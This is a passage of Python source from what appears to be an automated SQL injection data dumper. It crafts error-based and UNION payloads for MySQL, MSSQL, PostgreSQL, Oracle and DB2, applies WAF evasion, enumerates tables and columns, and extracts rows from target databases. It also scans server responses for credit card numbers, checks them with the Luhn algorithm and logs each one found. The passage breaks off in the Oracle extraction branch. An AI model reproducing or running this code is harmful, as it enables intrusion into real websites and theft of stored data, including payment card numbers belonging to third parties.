        1. The technique that originally detected the SQLi
        2. EXTRACTVALUE (cleanest extraction, ~32 char limit)
        3. FLOOR/RAND (longer output, but regex can be tricky)
        4. UPDATEXML (fallback)
        
        Args:
            sqli: SQLiResult with error injection_type
            session: aiohttp session
            subquery: SQL subquery to extract (without outer parens)
            
        Returns:
            Extracted string value, or None
        """
        scanner = self.scanner
        base, params = scanner._parse_url(sqli.url)
        original = params[sqli.parameter][0] if isinstance(params[sqli.parameter], list) else params[sqli.parameter]
        
        # Use the same prefix/suffix logic as all other methods
        prefix, suffix, _is_replace = self._determine_prefix_suffix(sqli, original)
        # For error-based extraction we need AND (not AND 1=2), strip the row-suppression part
        prefix = prefix.replace(' AND 1=2 ', ' AND ').replace(' AND 1=2', ' AND ')
        
        # Build ordered list of techniques to try
        injections = []
        
        if sqli.dbms in ("mysql", ""):
            # Always try EXTRACTVALUE first (cleanest parsing, ~32 chars)
            injections.append(f"{prefix}EXTRACTVALUE(1,CONCAT(0x7e,({subquery}),0x7e)) {suffix}")
            # Then UPDATEXML
            injections.append(f"{prefix}UPDATEXML(1,CONCAT(0x7e,({subquery}),0x7e),1) {suffix}")
            # Then FLOOR/RAND (can extract more data but regex is fragile)
            injections.append(
                f"{prefix}(SELECT 1 FROM (SELECT COUNT(*),CONCAT("
                f"({subquery}),FLOOR(RAND(0)*2))x FROM "
                f"information_schema.tables GROUP BY x)a) {suffix}"
            )
        elif sqli.dbms == "mssql":
            injections.append(f"{prefix}1=CONVERT(int,({subquery})) {suffix}")
        elif sqli.dbms == "postgresql":
            injections.append(f"{prefix}1=CAST(({subquery}) AS int) {suffix}")
        elif sqli.dbms == "oracle":
            injections.append(f"{prefix}1=CTXSYS.DRITHSX.SN(1,({subquery})) {suffix}")
        else:
            injections.append(f"{prefix}EXTRACTVALUE(1,CONCAT(0x7e,({subquery}),0x7e)) {suffix}")
            injections.append(
                f"{prefix}(SELECT 1 FROM (SELECT COUNT(*),CONCAT("
                f"({subquery}),FLOOR(RAND(0)*2))x FROM "
                f"information_schema.tables GROUP BY x)a) {suffix}"
            )
        
        for injection in injections:
            # v7.0 Step 4: Apply WAF evasion to error-based injection strings
            injection = self._apply_waf_evasion(injection)
            test_params = params.copy()
            test_params[sqli.parameter] = [str(original) + injection]
            test_url = scanner._build_url(base, test_params)
            
            body, _ = await scanner._fetch(test_url, session)
            if not body:
                continue
            
            # v12: Scan error response body for incidental card data leakage
            # (e.g. MSSQL conversion errors, MySQL duplicate entry with card numbers)
            self._scan_body_for_cards(body)
            
            val = self._parse_error_value(body)
            if val:
                return val
        
        return None

    def _parse_error_value(self, body: str) -> Optional[str]:
        """Extract value from an error message in the response body.
        
        Supports MySQL EXTRACTVALUE/UPDATEXML (~val~), FLOOR/RAND (Duplicate entry),
        MSSQL CONVERT, PostgreSQL CAST error patterns.
        """
        # EXTRACTVALUE/UPDATEXML: ~data~
        m = re.search(r"XPATH syntax error:\s*'~(.+?)~'", body, re.I)
        if m:
            return m.group(1).strip()
        
        # FLOOR/RAND: Duplicate entry 'data[0|1]' for key
        # FLOOR(RAND(0)*2) appends 0 or 1 — use greedy match up to last digit before ' for key
        m = re.search(r"Duplicate entry '(.+?)[01]' for key", body, re.I)
        if m:
            return m.group(1).strip()
        
        # MSSQL CONVERT
        m = re.search(r"Conversion failed when converting.*?value '(.+?)'", body, re.I | re.S)
        if m:
            return m.group(1).strip()
        
        # PostgreSQL CAST
        m = re.search(r'invalid input syntax for.*?"(.+?)"', body, re.I)
        if m:
            return m.group(1).strip()
        
        # Oracle CTXSYS
        m = re.search(r'ORA-\d+.*?:(.*?)$', body, re.I | re.M)
        if m:
            val = m.group(1).strip()
            if val and len(val) > 1:
                return val
        
        # Generic: look for common error patterns with embedded data
        m = re.search(r"(?:subquery returns|near) '(.+?)'", body, re.I)
        if m:
            val = m.group(1).strip()
            if val and len(val) > 2:
                return val
        
        return None

    # v12: Incidental card captures from error/response bodies
    _incidental_cards: List[Dict] = []
    _incidental_seen: set = set()

    _BODY_CC_RE = re.compile(
        r'(?<![0-9])'
        r'(?:4\d{3}[\s\-]?\d{4}[\s\-]?\d{4}[\s\-]?\d{1,4}'   # Visa
        r'|5[1-5]\d{2}[\s\-]?\d{4}[\s\-]?\d{4}[\s\-]?\d{4}'   # MC 51-55
        r'|2(?:22[1-9]|2[3-9]\d|[3-6]\d{2}|7[01]\d|720)\d{12}' # MC 2-series
        r'|3[47]\d{2}[\s\-]?\d{6}[\s\-]?\d{5}'                 # Amex
        r'|6(?:011|5\d{2})\d{12}'                                # Discover
        r'|62\d{14,17})'                                         # UnionPay
        r'(?![0-9])'
    )

    def _scan_body_for_cards(self, body: str) -> None:
        """Scan any response body for incidental card numbers (error messages, debug output)."""
        if not body or len(body) < 13:
            return
        for m in self._BODY_CC_RE.finditer(body):
            raw = m.group()
            digits = re.sub(r'[\s\-]', '', raw)
            if digits in self._incidental_seen or len(digits) < 13:
                continue
            # Quick Luhn check inline
            total = 0
            for i, d in enumerate(reversed(digits)):
                n = int(d)
                if i % 2 == 1:
                    n *= 2
                    if n > 9:
                        n -= 9
                total += n
            if total % 10 == 0:
                self._incidental_seen.add(digits)
                self._incidental_cards.append({
                    'number': raw,
                    'source': 'error_body_scan',
                })
                logger.info(f"[CardScan] Incidental card found in response body: {digits[:6]}...{digits[-4:]}")

    async def enumerate_tables(self, sqli: SQLiResult, 
                               session: aiohttp.ClientSession) -> List[str]:
        """Enumerate database tables through SQL injection.
        
        Args:
            sqli: SQLi vulnerability result
            session: aiohttp session
            
        Returns:
            List of table names
        """
        tables = []
        scanner = self.scanner
        base_url = sqli.url
        param = sqli.parameter
        
        base, params = scanner._parse_url(base_url)
        original = params[param][0] if isinstance(params[param], list) else params[param]
        
        # Determine injection prefix/suffix using scanner-detected values
        prefix, suffix, is_replace = self._determine_prefix_suffix(sqli, original)
        
        if sqli.injection_type == "union" and sqli.injectable_columns:
            null_list = ["NULL"] * sqli.column_count
            
            if sqli.dbms in ("mysql", ""):
                # MySQL: Extract from information_schema
                marker_start_str = f"mds{random.randint(10000, 99999)}"
                marker_end_str = f"mde{random.randint(10000, 99999)}"
                marker_start_hex = marker_start_str.encode().hex()
                marker_end_hex = marker_end_str.encode().hex()
                
                # Try each injectable column until one reflects
                for col_idx in sqli.injectable_columns:
                    for offset in range(0, 200, 20):
                        null_list_copy = null_list.copy()
                        null_list_copy[col_idx] = (
                            f"CONCAT(0x{marker_start_hex},"
                            f"GROUP_CONCAT(table_name SEPARATOR 0x2c),"
                            f"0x{marker_end_hex})"
                        )
                        
                        query = (
                            f"{prefix}UNION ALL SELECT {','.join(null_list_copy)} "
                            f"FROM information_schema.tables "
                            f"WHERE table_schema=database() "
                            f"LIMIT {offset},20{suffix}"
                        )
                        
                        test_params = params.copy()
                        test_params[param] = [self._inject_value(original, query, is_replace)]
                        test_url = scanner._build_url(base, test_params)
                    
                        body, _ = await scanner._fetch(test_url, session)
                        if body:
                            match = re.search(rf'{re.escape(marker_start_str)}(.+?){re.escape(marker_end_str)}', body)
                            if match:
                                found = match.group(1).split(",")
                                tables.extend(found)
                                if len(found) < 20:
                                    break
                            else:
                                break
                    # If we found tables with this column, stop trying others
                    if tables:
                        break
            
            elif sqli.dbms == "mssql":
                for col_idx in sqli.injectable_columns:
                    null_list_copy = null_list.copy()
                    null_list_copy[col_idx] = "name"
                    query = (
                        f"{prefix}UNION ALL SELECT {','.join(null_list_copy)} "
                        f"FROM sysobjects WHERE xtype='U'{suffix}"
                    )
                    test_params = params.copy()
                    test_params[param] = [self._inject_value(original, query, is_replace)]
                    test_url = scanner._build_url(base, test_params)
                    
                    body, _ = await scanner._fetch(test_url, session)
                    if body:
                        for t in re.findall(r'>\s*(\w+)\s*<', body):
                            if len(t) > 2 and t.lower() not in ("null", "tr", "td", "br", "div"):
                                tables.append(t)
                    if tables:
                        break
            
            elif sqli.dbms == "postgresql":
                for col_idx in sqli.injectable_columns:
                    null_list_copy = null_list.copy()
                    null_list_copy[col_idx] = "tablename"
                    query = (
                        f"{prefix}UNION ALL SELECT {','.join(null_list_copy)} "
                        f"FROM pg_tables WHERE schemaname='public'{suffix}"
                    )
                    test_params = params.copy()
                    test_params[param] = [self._inject_value(original, query, is_replace)]
                    test_url = scanner._build_url(base, test_params)
                    
                    body, _ = await scanner._fetch(test_url, session)
                    if body:
                        for t in re.findall(r'>\s*(\w+)\s*<', body):
                            if len(t) > 2 and t.lower() not in ("null", "tr", "td", "br", "div"):
                                tables.append(t)
                    if tables:
                        break
        
        # Deduplicate
        tables = list(dict.fromkeys(tables))
        
        # Fallback: if GROUP_CONCAT returned 0 tables, try per-row extraction
        if not tables and sqli.injection_type == "union" and sqli.injectable_columns:
            if sqli.dbms in ("mysql", ""):
                marker_s = f"mts{random.randint(10000, 99999)}"
                marker_e = f"mte{random.randint(10000, 99999)}"
                ms_hex = marker_s.encode().hex()
                me_hex = marker_e.encode().hex()
                
                for col_idx in sqli.injectable_columns[:2]:
                    null_list_copy = ["NULL"] * sqli.column_count
                    null_list_copy[col_idx] = f"CONCAT(0x{ms_hex},table_name,0x{me_hex})"
                    
                    query = (
                        f"{prefix}UNION ALL SELECT {','.join(null_list_copy)} "
                        f"FROM information_schema.tables "
                        f"WHERE table_schema=database(){suffix}"
                    )
                    test_params = params.copy()
                    test_params[param] = [self._inject_value(original, query, is_replace)]
                    test_url = scanner._build_url(base, test_params)
                    
                    body, _ = await scanner._fetch(test_url, session)
                    if body:
                        for m in re.finditer(rf'{re.escape(marker_s)}(.+?){re.escape(marker_e)}', body):
                            tname = m.group(1).strip()
                            if tname and tname.lower() not in ("null",):
                                tables.append(tname)
                    if tables:
                        break
                
                tables = list(dict.fromkeys(tables))
                if tables:
                    logger.info(f"Fallback enumerated {len(tables)} tables from {base_url}")
        
        # ── Error-based table enumeration ──
        if not tables and sqli.injection_type == "error":
            logger.info(f"Attempting error-based table enumeration for {base_url}")
            if sqli.dbms in ("mysql", ""):
                # Try GROUP_CONCAT first (returns up to ~1024 chars)
                val = await self._error_extract(
                    sqli, session,
                    "SELECT GROUP_CONCAT(table_name SEPARATOR ',') "
                    "FROM information_schema.tables WHERE table_schema=database()"
                )
                if val and ',' in val:
                    tables = [t.strip() for t in val.split(',') if t.strip()]
                elif val:
                    tables = [val.strip()]
                
                # If GROUP_CONCAT was truncated or failed, try per-row
                if not tables or (len(tables) == 1 and len(tables[0]) > 28):
                    tables = []
                    for i in range(50):
                        val = await self._error_extract(
                            sqli, session,
                            f"SELECT table_name FROM information_schema.tables "
                            f"WHERE table_schema=database() LIMIT {i},1"
                        )
                        if not val:
                            break
                        tables.append(val.strip())
                        await asyncio.sleep(0.2)
            
            elif sqli.dbms == "mssql":
                seen = set()
                for i in range(50):
                    not_in = ",".join(f"'{t}'" for t in seen) if seen else "''"
                    val = await self._error_extract(
                        sqli, session,
                        f"SELECT TOP 1 table_name FROM information_schema.tables "
                        f"WHERE table_type='BASE TABLE' AND table_name NOT IN ({not_in})"
                    )
                    if not val or val in seen:
                        break
                    tables.append(val.strip())
                    seen.add(val.strip())
                    await asyncio.sleep(0.2)
            
            elif sqli.dbms == "postgresql":
                for i in range(50):
                    val = await self._error_extract(
                        sqli, session,
                        f"SELECT tablename FROM pg_tables "
                        f"WHERE schemaname='public' LIMIT 1 OFFSET {i}"
                    )
                    if not val:
                        break
                    tables.append(val.strip())
                    await asyncio.sleep(0.2)
            
            tables = list(dict.fromkeys(tables))
            if tables:
                logger.info(f"Error-based enumerated {len(tables)} tables from {base_url}")

        logger.info(f"Enumerated {len(tables)} tables from {base_url}")
        return tables

    async def enumerate_columns(self, sqli: SQLiResult, table: str,
                                 session: aiohttp.ClientSession) -> List[str]:
        """Enumerate columns for a specific table.
        
        Args:
            sqli: SQLi vulnerability result
            table: Table name to enumerate columns for
            session: aiohttp session
            
        Returns:
            List of column names
        """
        columns = []
        scanner = self.scanner
        base, params = scanner._parse_url(sqli.url)
        original = params[sqli.parameter][0] if isinstance(params[sqli.parameter], list) else params[sqli.parameter]
        
        # Determine injection prefix/suffix using scanner-detected values
        prefix, suffix, is_replace = self._determine_prefix_suffix(sqli, original)
        
        if sqli.injection_type == "union" and sqli.injectable_columns:
            null_list = ["NULL"] * sqli.column_count
            
            if sqli.dbms in ("mysql", ""):
                marker_start_str = f"mcs{random.randint(10000, 99999)}"
                marker_end_str = f"mce{random.randint(10000, 99999)}"
                marker_start_hex = marker_start_str.encode().hex()
                marker_end_hex = marker_end_str.encode().hex()
                
                for col_idx in sqli.injectable_columns:
                    null_list_copy = null_list.copy()
                    null_list_copy[col_idx] = (
                        f"CONCAT(0x{marker_start_hex},"
                        f"GROUP_CONCAT(column_name SEPARATOR 0x2c),"
                        f"0x{marker_end_hex})"
                    )
                    
                    query = (
                        f"{prefix}UNION ALL SELECT {','.join(null_list_copy)} "
                        f"FROM information_schema.columns "
                        f"WHERE table_schema=database() AND table_name='{table}'{suffix}"
                    )
                    
                    test_params = params.copy()
                    test_params[sqli.parameter] = [self._inject_value(original, query, is_replace)]
                    test_url = scanner._build_url(base, test_params)
                    
                    body, _ = await scanner._fetch(test_url, session)
                    if body:
                        match = re.search(rf'{re.escape(marker_start_str)}(.+?){re.escape(marker_end_str)}', body)
                        if match:
                            columns = match.group(1).split(",")
                    if columns:
                        break
            
            elif sqli.dbms == "mssql":
                for col_idx in sqli.injectable_columns:
                    null_list_copy = null_list.copy()
                    null_list_copy[col_idx] = "column_name"
                    query = (
                        f"{prefix}UNION ALL SELECT {','.join(null_list_copy)} "
                        f"FROM information_schema.columns "
                        f"WHERE table_name='{table}'{suffix}"
                    )
                    test_params = params.copy()
                    test_params[sqli.parameter] = [self._inject_value(original, query, is_replace)]
                    test_url = scanner._build_url(base, test_params)
                    
                    body, _ = await scanner._fetch(test_url, session)
                    if body:
                        for c in re.findall(r'>\s*(\w+)\s*<', body):
                            if len(c) > 1 and c.lower() not in ("null", "tr", "td", "br", "div"):
                                columns.append(c)
                    if columns:
                        break
            
            elif sqli.dbms == "postgresql":
                for col_idx in sqli.injectable_columns:
                    null_list_copy = null_list.copy()
                    null_list_copy[col_idx] = "column_name"
                    query = (
                        f"{prefix}UNION ALL SELECT {','.join(null_list_copy)} "
                        f"FROM information_schema.columns "
                        f"WHERE table_name='{table}'{suffix}"
                    )
                    test_params = params.copy()
                    test_params[sqli.parameter] = [self._inject_value(original, query, is_replace)]
                    test_url = scanner._build_url(base, test_params)
                    
                    body, _ = await scanner._fetch(test_url, session)
                    if body:
                        for c in re.findall(r'>\s*(\w+)\s*<', body):
                            if len(c) > 1 and c.lower() not in ("null", "tr", "td", "br", "div"):
                                columns.append(c)
                    if columns:
                        break
        
        # ── Error-based column enumeration ──
        if not columns and sqli.injection_type == "error":
            logger.info(f"Attempting error-based column enumeration for table '{table}'")
            # Use hex encoding for table name to avoid quote conflicts in injection
            table_hex = f"0x{table.encode().hex()}"
            
            if sqli.dbms in ("mysql", ""):
                # Try GROUP_CONCAT first
                val = await self._error_extract(
                    sqli, session,
                    f"SELECT GROUP_CONCAT(column_name SEPARATOR 0x2c) "
                    f"FROM information_schema.columns "
                    f"WHERE table_schema=database() AND table_name={table_hex}"
                )
                if val and ',' in val:
                    columns = [c.strip() for c in val.split(',') if c.strip()]
                elif val:
                    columns = [val.strip()]
                
                # Per-row fallback if GROUP_CONCAT truncated
                if not columns or (len(columns) == 1 and len(columns[0]) > 28):
                    columns = []
                    for i in range(60):
                        val = await self._error_extract(
                            sqli, session,
                            f"SELECT column_name FROM information_schema.columns "
                            f"WHERE table_schema=database() AND table_name={table_hex} LIMIT {i},1"
                        )
                        if not val:
                            break
                        columns.append(val.strip())
                        await asyncio.sleep(0.15)
            
            elif sqli.dbms == "mssql":
                safe_table = table.replace("'", "''")
                seen = set()
                for i in range(60):
                    not_in = ",".join(f"'{c}'" for c in seen) if seen else "''"
                    val = await self._error_extract(
                        sqli, session,
                        f"SELECT TOP 1 column_name FROM information_schema.columns "
                        f"WHERE table_name='{safe_table}' AND column_name NOT IN ({not_in})"
                    )
                    if not val or val in seen:
                        break
                    columns.append(val.strip())
                    seen.add(val.strip())
                    await asyncio.sleep(0.15)
            
            elif sqli.dbms == "postgresql":
                safe_table = table.replace("'", "''")
                for i in range(60):
                    val = await self._error_extract(
                        sqli, session,
                        f"SELECT column_name FROM information_schema.columns "
                        f"WHERE table_name='{safe_table}' LIMIT 1 OFFSET {i}"
                    )
                    if not val:
                        break
                    columns.append(val.strip())
                    await asyncio.sleep(0.15)
            
            columns = list(dict.fromkeys(columns))
            if columns:
                logger.info(f"Error-based enumerated {len(columns)} columns from '{table}'")

        columns = list(dict.fromkeys(columns))
        logger.info(f"Enumerated {len(columns)} columns from table '{table}'")
        return columns

    @staticmethod
    def _build_not_null_where(columns: List[str], max_cols: int = 5) -> str:
        """v7.0 Step 8: Build WHERE clause filtering all-NULL rows.

        Returns e.g. 'col1 IS NOT NULL OR col2 IS NOT NULL'.
        Empty string if no usable columns.
        """
        check_cols = columns[:max_cols]
        if not check_cols:
            return ""
        return " OR ".join(f"{c} IS NOT NULL" for c in check_cols)

    async def extract_data(self, sqli: SQLiResult, table: str, columns: List[str],
                           session: aiohttp.ClientSession, limit: int = None,
                           offset: int = 0) -> List[Dict]:
        """Extract actual data from a table using union or error-based injection.
        
        Args:
            sqli: SQLi vulnerability result
            table: Table to extract from
            columns: Columns to extract
            session: aiohttp session
            limit: Max rows to extract
            offset: Row offset for pagination (v7.2 D9 fix)
            
        Returns:
            List of row dictionaries
        """
        # H-fix: Validate SQL identifiers to prevent second-order injection
        if not _SAFE_SQL_IDENT.match(table):
            logger.warning(f"[SQLiDumper] Rejecting unsafe table name: {table!r}")
            return []
        columns = [c for c in columns if _SAFE_SQL_IDENT.match(c)]
        if not columns:
            logger.warning(f"[SQLiDumper] No safe column names for table {table}")
            return []

        if limit is None:
            limit = self.max_rows
        
        rows = []
        scanner = self.scanner
        base, params = scanner._parse_url(sqli.url)
        original = params[sqli.parameter][0] if isinstance(params[sqli.parameter], list) else params[sqli.parameter]
        
        # v7.0 Step 8: Build NOT NULL filter to skip all-NULL rows
        _nn_where = self._build_not_null_where(columns)
        _nn_sql = f" WHERE ({_nn_where})" if _nn_where else ""
        _nn_and = f" AND ({_nn_where})" if _nn_where else ""
        
        # ── Error-based extraction ──
        if sqli.injection_type == "error":
            logger.info(f"Error-based data extraction from {table} ({len(columns)} cols, limit={limit})")
            max_err_rows = min(limit, 200)  # v7.2 D1: Raised from 30 → 200
            
            if sqli.dbms in ("mysql", ""):
                # Extract row by row, column by column via CONCAT
                for row_idx in range(max_err_rows):
                    # Build CONCAT of all columns
                    concat_parts = ",".join([f"IFNULL({c},'NULL')" for c in columns])
                    val = await self._error_extract(
                        sqli, session,
                        f"SELECT CONCAT_WS(0x7c7c,{concat_parts}) FROM {table}{_nn_sql} LIMIT {offset + row_idx},1"
                    )
                    if not val:
                        # CONCAT may be too long for error (~32 char limit), try column-by-column
                        if row_idx == 0 and len(columns) > 2:
                            row = {}
                            for col in columns:
                                cval = await self._error_extract(
                                    sqli, session,
                                    f"SELECT IFNULL({col},'NULL') FROM {table}{_nn_sql} LIMIT {offset + row_idx},1"
                                )
                                if cval is not None:
                                    row[col] = cval
                                await asyncio.sleep(0.1)
                            if row:
                                rows.append(row)
                                # Continue column-by-column for remaining rows
                                for ri in range(1, max_err_rows):
                                    rw = {}
                                    for col in columns:
                                        cv = await self._error_extract(
                                            sqli, session,
                                            f"SELECT IFNULL({col},'NULL') FROM {table}{_nn_sql} LIMIT {offset + ri},1"
                                        )
                                        if cv is not None:
                                            rw[col] = cv
                                        await asyncio.sleep(0.1)
                                    if not rw:
                                        break
                                    rows.append(rw)
                        break
                    
                    values = val.split("||")
                    if len(values) == len(columns):
                        row = {columns[i]: values[i].strip() for i in range(len(columns))}
                        rows.append(row)
                    elif len(values) > len(columns):
                        row = {columns[i]: values[i].strip() for i in range(len(columns))}
                        rows.append(row)
                    else:
                        # Partial data — still useful
                        row = {}
                        for i, v in enumerate(values):
                            if i < len(columns):
                                row[columns[i]] = v.strip()
                        if row:
                            rows.append(row)
                    await asyncio.sleep(0.2)
            
            elif sqli.dbms == "mssql":
                for row_idx in range(max_err_rows):
                    concat_parts = "+CHAR(124)+CHAR(124)+".join(
                        [f"ISNULL(CAST({c} AS VARCHAR(MAX)),'NULL')" for c in columns]
                    )
                    not_in = ""
                    if rows:
                        # Use first column as filter to get next rows
                        seen = [r.get(columns[0], '') for r in rows]
                        escaped_vals = [("'" + s.replace(chr(39), chr(39)+chr(39)) + "'") for s in seen]
                        not_in = f" AND {columns[0]} NOT IN ({','.join(escaped_vals)})"
                    val = await self._error_extract(
                        sqli, session,
                        f"SELECT TOP 1 {concat_parts} FROM {table} WHERE 1=1{_nn_and}{not_in}"
                    )
                    if not val:
                        break
                    values = val.split("||")
                    if len(values) >= len(columns):
                        row = {columns[i]: values[i].strip() for i in range(len(columns))}
                        rows.append(row)
                    await asyncio.sleep(0.2)
            
            elif sqli.dbms == "postgresql":
                for row_idx in range(max_err_rows):
                    concat_parts = "||CHR(124)||CHR(124)||".join(
                        [f"COALESCE(CAST({c} AS TEXT),'NULL')" for c in columns]
                    )
                    val = await self._error_extract(
                        sqli, session,
                        f"SELECT {concat_parts} FROM {table}{_nn_sql} LIMIT 1 OFFSET {offset + row_idx}"
                    )
                    if not val:
                        break
                    values = val.split("||")
                    if len(values) >= len(columns):
                        row = {columns[i]: values[i].strip() for i in range(len(columns))}
                        rows.append(row)
                    await asyncio.sleep(0.2)

            # v7.2 M1: DB2 error-based extraction
            elif sqli.dbms == "db2":
                for row_idx in range(max_err_rows):
                    concat_parts = "||CHR(124)||CHR(124)||".join(
                        [f"COALESCE(CAST({c} AS VARCHAR(512)),'NULL')" for c in columns]
                    )
                    val = await self._error_extract(
                        sqli, session,
                        f"SELECT {concat_parts} FROM {table}{_nn_sql} "
                        f"OFFSET {offset + row_idx} ROWS FETCH FIRST 1 ROWS ONLY"
                    )
                    if not val:
                        break
                    values = val.split("||")
                    if len(values) >= len(columns):
                        row = {columns[i]: values[i].strip() for i in range(len(columns))}
                        rows.append(row)
                    await asyncio.sleep(0.2)
            
            logger.info(f"Error-based extracted {len(rows)} rows from {table}")
            return rows
        
        if sqli.injection_type != "union" or not sqli.injectable_columns:
            return rows
        
        null_list = ["NULL"] * sqli.column_count
        
        # Determine injection prefix/suffix using scanner-detected values
        prefix, suffix, is_replace = self._determine_prefix_suffix(sqli, original)
        
        # Build CONCAT expression for all target columns
        separator = "0x7c7c"  # ||
        row_separator = "0x3c62723e"  # <br>
        
        marker_start_str = f"mdd{random.randint(10000, 99999)}"
        marker_end_str = f"mdx{random.randint(10000, 99999)}"
        marker_start_hex = marker_start_str.encode().hex()
        marker_end_hex = marker_end_str.encode().hex()
        
        if sqli.dbms in ("mysql", ""):
            concat_cols = ",".join([f"IFNULL({c},'NULL')" for c in columns])
            
            # Per-row extraction avoids MySQL group_concat_max_len (default 1024)
            # which silently truncates long column values
            for col_idx in sqli.injectable_columns:
                found_any = False
                for row_idx in range(limit):
                    null_list_copy = null_list.copy()
                    null_list_copy[col_idx] = (
                        f"CONCAT(0x{marker_start_hex},"
                        f"CONCAT_WS({separator},{concat_cols}),"
                        f"0x{marker_end_hex})"
                    )
                
                    query = (
                        f"{prefix}UNION ALL SELECT {','.join(null_list_copy)} "
                        f"FROM {table}{_nn_sql} LIMIT {offset + row_idx},1{suffix}"
                    )
                    
                    test_params = params.copy()
                    test_params[sqli.parameter] = [self._inject_value(original, query, is_replace)]
                    test_url = scanner._build_url(base, test_params)
                    
                    body, _ = await scanner._fetch(test_url, session)
                    if not body:
                        break
                    
                    match = re.search(rf'{re.escape(marker_start_str)}(.+?){re.escape(marker_end_str)}', body, re.S)
                    if not match:
                        # Try once more before giving up (may need different col)
                        if row_idx == 0:
                            break  # first row failed, try next injectable col
                        break  # no more rows
                    
                    found_any = True
                    raw = match.group(1).strip()
                    if not raw:
                        break
                    values = raw.split("||")
                    if len(values) == len(columns):
                        row = {columns[i]: values[i].strip() for i in range(len(columns))}
                        rows.append(row)
                    elif len(values) > len(columns):
                        # Column values contain || themselves — take first N
                        row = {columns[i]: values[i].strip() for i in range(len(columns))}
                        rows.append(row)
                    
                if found_any:
                    break  # Found rows with this column, stop trying others
        
        elif sqli.dbms == "mssql":
            # MSSQL: Use FOR XML PATH with ROW_NUMBER for offset support (v7.2 D9)
            concat_cols = "+CHAR(124)+CHAR(124)+".join([f"ISNULL(CAST({c} AS VARCHAR(MAX)),'NULL')" for c in columns])
            
            for col_idx in sqli.injectable_columns:
                null_list_copy = null_list.copy()
                if offset > 0:
                    # Use ROW_NUMBER subquery for offset-based pagination
                    _rn_cols = ",".join(columns)
                    null_list_copy[col_idx] = (
                        f"STUFF((SELECT CHAR(60)+CHAR(98)+CHAR(114)+CHAR(62)+"
                        f"{concat_cols} FROM (SELECT {_rn_cols},ROW_NUMBER() OVER(ORDER BY (SELECT NULL)) AS __rn "
                        f"FROM {table} WHERE 1=1{_nn_and}) __t WHERE __rn>{offset} AND __rn<={offset + limit} "
                        f"FOR XML PATH('')),1,0,'')"
                    )
                else:
                    null_list_copy[col_idx] = (
                        f"STUFF((SELECT TOP {limit} CHAR(60)+CHAR(98)+CHAR(114)+CHAR(62)+"
                        f"{concat_cols} FROM {table}{_nn_sql} FOR XML PATH('')),1,0,'')"
                    )
                
                query = f"{prefix}UNION ALL SELECT {','.join(null_list_copy)}{suffix}"
                test_params = params.copy()
                test_params[sqli.parameter] = [self._inject_value(original, query, is_replace)]
                test_url = scanner._build_url(base, test_params)
                
                body, _ = await scanner._fetch(test_url, session)
                if body:
                    for raw_row in re.findall(r'<br>(.+?)(?=<br>|$)', body):
                        values = raw_row.split("||")
                        if len(values) == len(columns):
                            row = {columns[i]: values[i] for i in range(len(columns))}
                            rows.append(row)
                if rows:
                    break

            # v7.2 D3: MSSQL per-row fallback if FOR XML PATH returned nothing
            if not rows:
                marker_s = f"ms{random.randint(10000,99999)}"
                marker_e = f"mx{random.randint(10000,99999)}"
                marker_s_chr = "+".join([f"CHAR({ord(ch)})" for ch in marker_s])
                marker_e_chr = "+".join([f"CHAR({ord(ch)})" for ch in marker_e])
                for col_idx in sqli.injectable_columns:
                    found_any = False
                    for row_idx in range(limit):
                        null_list_copy = null_list.copy()
                        null_list_copy[col_idx] = (
                            f"{marker_s_chr}+{concat_cols}+{marker_e_chr}"
                        )
                        _rn_cols = ",".join(columns)
                        query = (
                            f"{prefix}UNION ALL SELECT {','.join(null_list_copy)} "
                            f"FROM (SELECT {_rn_cols},ROW_NUMBER() OVER(ORDER BY (SELECT NULL)) AS __rn "
                            f"FROM {table} WHERE 1=1{_nn_and}) __t "
                            f"WHERE __rn={offset + row_idx + 1}{suffix}"
                        )
                        test_params = params.copy()
                        test_params[sqli.parameter] = [self._inject_value(original, query, is_replace)]
                        test_url = scanner._build_url(base, test_params)
                        body, _ = await scanner._fetch(test_url, session)
                        if not body:
                            break
                        match = re.search(rf'{re.escape(marker_s)}(.+?){re.escape(marker_e)}', body, re.S)
                        if not match:
                            if row_idx == 0:
                                break
                            break
                        found_any = True
                        raw = match.group(1).strip()
                        if not raw:
                            break
                        values = raw.split("||")
                        if len(values) >= len(columns):
                            row = {columns[i]: values[i].strip() for i in range(len(columns))}
                            rows.append(row)
                    if found_any:
                        break
        
        elif sqli.dbms == "postgresql":
            # PostgreSQL: COALESCE + CAST + || concatenation
            concat_cols = "||CHR(124)||CHR(124)||".join(
                [f"COALESCE(CAST({c} AS TEXT),'NULL')" for c in columns]
            )
            marker_s = f"mdd{random.randint(10000,99999)}"
            marker_e = f"mdx{random.randint(10000,99999)}"
            marker_s_chr = "||".join([f"CHR({ord(ch)})" for ch in marker_s])
            marker_e_chr = "||".join([f"CHR({ord(ch)})" for ch in marker_e])
            
            for col_idx in sqli.injectable_columns:
                found_any = False
                for row_idx in range(limit):
                    null_list_copy = null_list.copy()
                    null_list_copy[col_idx] = (
                        f"{marker_s_chr}||{concat_cols}||{marker_e_chr}"
                    )
                    query = (
                        f"{prefix}UNION ALL SELECT {','.join(null_list_copy)} "
                        f"FROM {table}{_nn_sql} LIMIT 1 OFFSET {offset + row_idx}{suffix}"
                    )
                    test_params = params.copy()
                    test_params[sqli.parameter] = [self._inject_value(original, query, is_replace)]
                    test_url = scanner._build_url(base, test_params)
                    body, _ = await scanner._fetch(test_url, session)
                    if not body:
                        break
                    match = re.search(rf'{re.escape(marker_s)}(.+?){re.escape(marker_e)}', body, re.S)
                    if not match:
                        if row_idx == 0:
                            break
                        break
                    found_any = True
                    raw = match.group(1).strip()
                    if not raw:
                        break
                    values = raw.split("||")
                    if len(values) >= len(columns):
                        row = {columns[i]: values[i].strip() for i in range(len(columns))}
                        rows.append(row)
                if found_any:
                    break
        
        elif sqli.dbms == "oracle":
            # Oracle: Use ROWNUM + CONCAT (via ||)
            concat_cols = "||CHR(124)||CHR(124)||".join(
                [f"NVL(TO_CHAR({c}),'NULL')" for c in columns]
            )
            marker_s = f"ora{random.randint(10000,99999)}"
            marker_e = f"orx{random.randint(10000,99999)}"
            marker_s_chr = "||".join([f"CHR({ord(ch)})" for ch in marker_s])
            marker_e_chr = "||".join([f"CHR({ord(ch)})" for ch in marker_e])
            
            for col_idx in sqli.injectable_columns:
                found_any = False
                for row_idx in range(limit):
                    null_list_copy = null_list.copy()
                    null_list_copy[col_idx] = f"{marker_s_chr}||{concat_cols}||{marker_e_chr}"
                    query = (
                        f"{prefix}UNION ALL SELECT {','.join(null_list_copy)} "
                        f"FROM (SELECT {','.join(columns)}, ROWNUM rn FROM {table}{_nn_sql}) "
